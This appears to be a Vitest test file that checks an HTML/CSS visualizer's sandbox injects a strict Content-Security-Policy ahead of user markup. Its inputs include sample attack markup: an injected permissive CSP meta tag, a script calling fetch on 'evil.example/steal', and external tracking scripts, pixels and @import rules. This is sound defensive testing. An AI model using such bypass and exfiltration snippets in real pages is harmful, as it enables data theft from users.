import { describe, expect, it } from 'vitest';
import { HTML_CSS_PRESETS } from '../htmlCss/presets';
import {
  buildSandboxedHtmlSrcDoc,
  parseHtmlDomTreeWithDiagnostics,
  parseSandboxMessage,
  SANDBOX_HTML_CSP,
} from '../htmlCss/parser';
import { traceHtmlCssVisualizer } from '../htmlCss/interpreter';

function extractCspDirectives(srcDoc: string): Map<string, string> {
  const match = srcDoc.match(
    /<meta\s+http-equiv="Content-Security-Policy"\s+content="([^"]+)"\s*\/?>/i
  );
  if (!match) return new Map();
  const map = new Map<string, string>();
  for (const part of match[1].split(';')) {
    const trimmed = part.trim();
    if (!trimmed) continue;
    const spaceIdx = trimmed.indexOf(' ');
    if (spaceIdx === -1) {
      map.set(trimmed.toLowerCase(), '');
    } else {
      map.set(
        trimmed.slice(0, spaceIdx).trim().toLowerCase(),
        trimmed.slice(spaceIdx + 1).trim()
      );
    }
  }
  return map;
}

describe('Part 5.1: HTML/CSS Sandbox CSP & Security Hardening', () => {
  it('enforces strict offline CSP blocking external fetch, images, scripts, styles, fonts, and frames', () => {
    const srcDoc = buildSandboxedHtmlSrcDoc('<div class="box">Hello</div>');
    const directives = extractCspDirectives(srcDoc);

    expect(directives.size).toBeGreaterThanOrEqual(10);
    expect(directives.get('default-src')).toBe("'none'");
    expect(directives.get('connect-src')).toBe("'none'");
    expect(directives.get('frame-src')).toBe("'none'");
    expect(directives.get('child-src')).toBe("'none'");
    expect(directives.get('object-src')).toBe("'none'");
    expect(directives.get('form-action')).toBe("'none'");
    expect(directives.get('base-uri')).toBe("'none'");
    expect(directives.get('img-src')).toBe('data: blob:');
    expect(directives.get('font-src')).toBe('data:');

    // Preserves legitimate inline CSS & JS inside the sandbox while blocking external/eval JS
    expect(directives.get('style-src')).toBe("'unsafe-inline'");
    expect(directives.get('script-src')).toBe("'unsafe-inline'");
    expect(SANDBOX_HTML_CSP).not.toContain('http:');
    expect(SANDBOX_HTML_CSP).not.toContain('https:');
    expect(SANDBOX_HTML_CSP).not.toContain('*');
    expect(SANDBOX_HTML_CSP).not.toContain('unsafe-eval');
  });

  it('injects strict CSP ahead of user tags in full <html><head> documents and shell-less <html> documents', () => {
    const fullDoc = `<!doctype html>
<html>
<head>
  <link rel="stylesheet" href="https://evil.example/ext.css" />
  <script src="https://evil.example/ext.js"></script>
</head>
<body>
  <img src="https://evil.example/pixel.png" />
</body>
</html>`;

    const builtFull = buildSandboxedHtmlSrcDoc(fullDoc);
    const cspIdx = builtFull.indexOf('http-equiv="Content-Security-Policy"');
    const extCssIdx = builtFull.indexOf('https://evil.example/ext.css');
    const extJsIdx = builtFull.indexOf('https://evil.example/ext.js');
    expect(cspIdx).toBeGreaterThan(-1);
    expect(cspIdx).toBeLessThan(extCssIdx);
    expect(cspIdx).toBeLessThan(extJsIdx);
    expect(extractCspDirectives(builtFull).get('connect-src')).toBe("'none'");
    expect(builtFull).toContain('XRAY_INSPECT');
    expect(builtFull).toContain('XRAY_METRICS');

    const noHeadDoc = `<html><body><p>Test</p></body></html>`;
    const builtNoHead = buildSandboxedHtmlSrcDoc(noHeadDoc);
    expect(builtNoHead).toContain('<head><meta http-equiv="Content-Security-Policy"');
    expect(extractCspDirectives(builtNoHead).get('img-src')).toBe('data: blob:');
  });

  it('keeps strict CSP ahead of attacker-injected permissive CSP meta tags', () => {
    const bypassAttempt = `<meta http-equiv="Content-Security-Policy" content="default-src * 'unsafe-eval'">
<script>fetch("https://evil.example/steal");</script>`;
    const built = buildSandboxedHtmlSrcDoc(bypassAttempt);
    const strictIdx = built.indexOf(SANDBOX_HTML_CSP);
    const userMetaIdx = built.indexOf("default-src * 'unsafe-eval'");
    expect(strictIdx).toBeGreaterThan(-1);
    expect(strictIdx).toBeLessThan(userMetaIdx);
  });

  it('preserves all existing HTML/CSS presets, DOM parsing, and Box Model inspector messaging', () => {
    for (const preset of HTML_CSS_PRESETS) {
      const trace = traceHtmlCssVisualizer(preset.code);
      expect(trace.parseError).toBeUndefined();
      expect(trace.frames).toHaveLength(1);
      expect(trace.frames[0].domTree?.children.length).toBeGreaterThan(0);

      const srcDoc = buildSandboxedHtmlSrcDoc(preset.code);
      expect(extractCspDirectives(srcDoc).get('connect-src')).toBe("'none'");
      expect(srcDoc).toContain('window.parent.postMessage');
      expect(srcDoc).toContain('XRAY_NODE_CLICKED');
    }

    const sample = `<style>.card { padding: 20px; }</style><div class="card" id="box">Hi</div><script>window.__ok = true;</script>`;
    const parsed = parseHtmlDomTreeWithDiagnostics(sample);
    expect(parsed.warnings).toHaveLength(0);
    expect(parsed.root.children[0].xrayId).toBe('root.0');

    expect(
      parseSandboxMessage({
        type: 'XRAY_METRICS',
        metrics: {
          xrayId: 'root.0',
          tagName: 'div',
          selectorLabel: 'div#box.card',
          width: 200,
          height: 50,
          margin: { top: 0, right: 0, bottom: 0, left: 0 },
          border: { top: 0, right: 0, bottom: 0, left: 0 },
          padding: { top: 20, right: 20, bottom: 20, left: 20 },
          display: 'block',
          position: 'static',
          boxSizing: 'border-box',
        },
      })?.type
    ).toBe('XRAY_METRICS');
  });

  it('blocks external scripts, links, and CSS @import rules while allowing inline CSS & JS', () => {
    const snippet = `<style>
  @import url("https://evil.example/remote.css");
  .card { padding: 14px; color: #38BDF8; }
</style>
<link rel="stylesheet" href="https://evil.example/theme.css" />
<script src="https://evil.example/track.js"></script>
<div class="card" id="box">Inline Safe</div>
<script>document.getElementById('box').dataset.ok = '1';</script>`;

    const srcDoc = buildSandboxedHtmlSrcDoc(snippet);
    const directives = extractCspDirectives(srcDoc);
    expect(directives.get('default-src')).toBe("'none'");
    expect(directives.get('style-src')).toBe("'unsafe-inline'");
    expect(directives.get('script-src')).toBe("'unsafe-inline'");
    expect(directives.get('connect-src')).toBe("'none'");
    expect(directives.get('img-src')).toBe('data: blob:');
    expect(directives.get('frame-src')).toBe("'none'");
  });
});
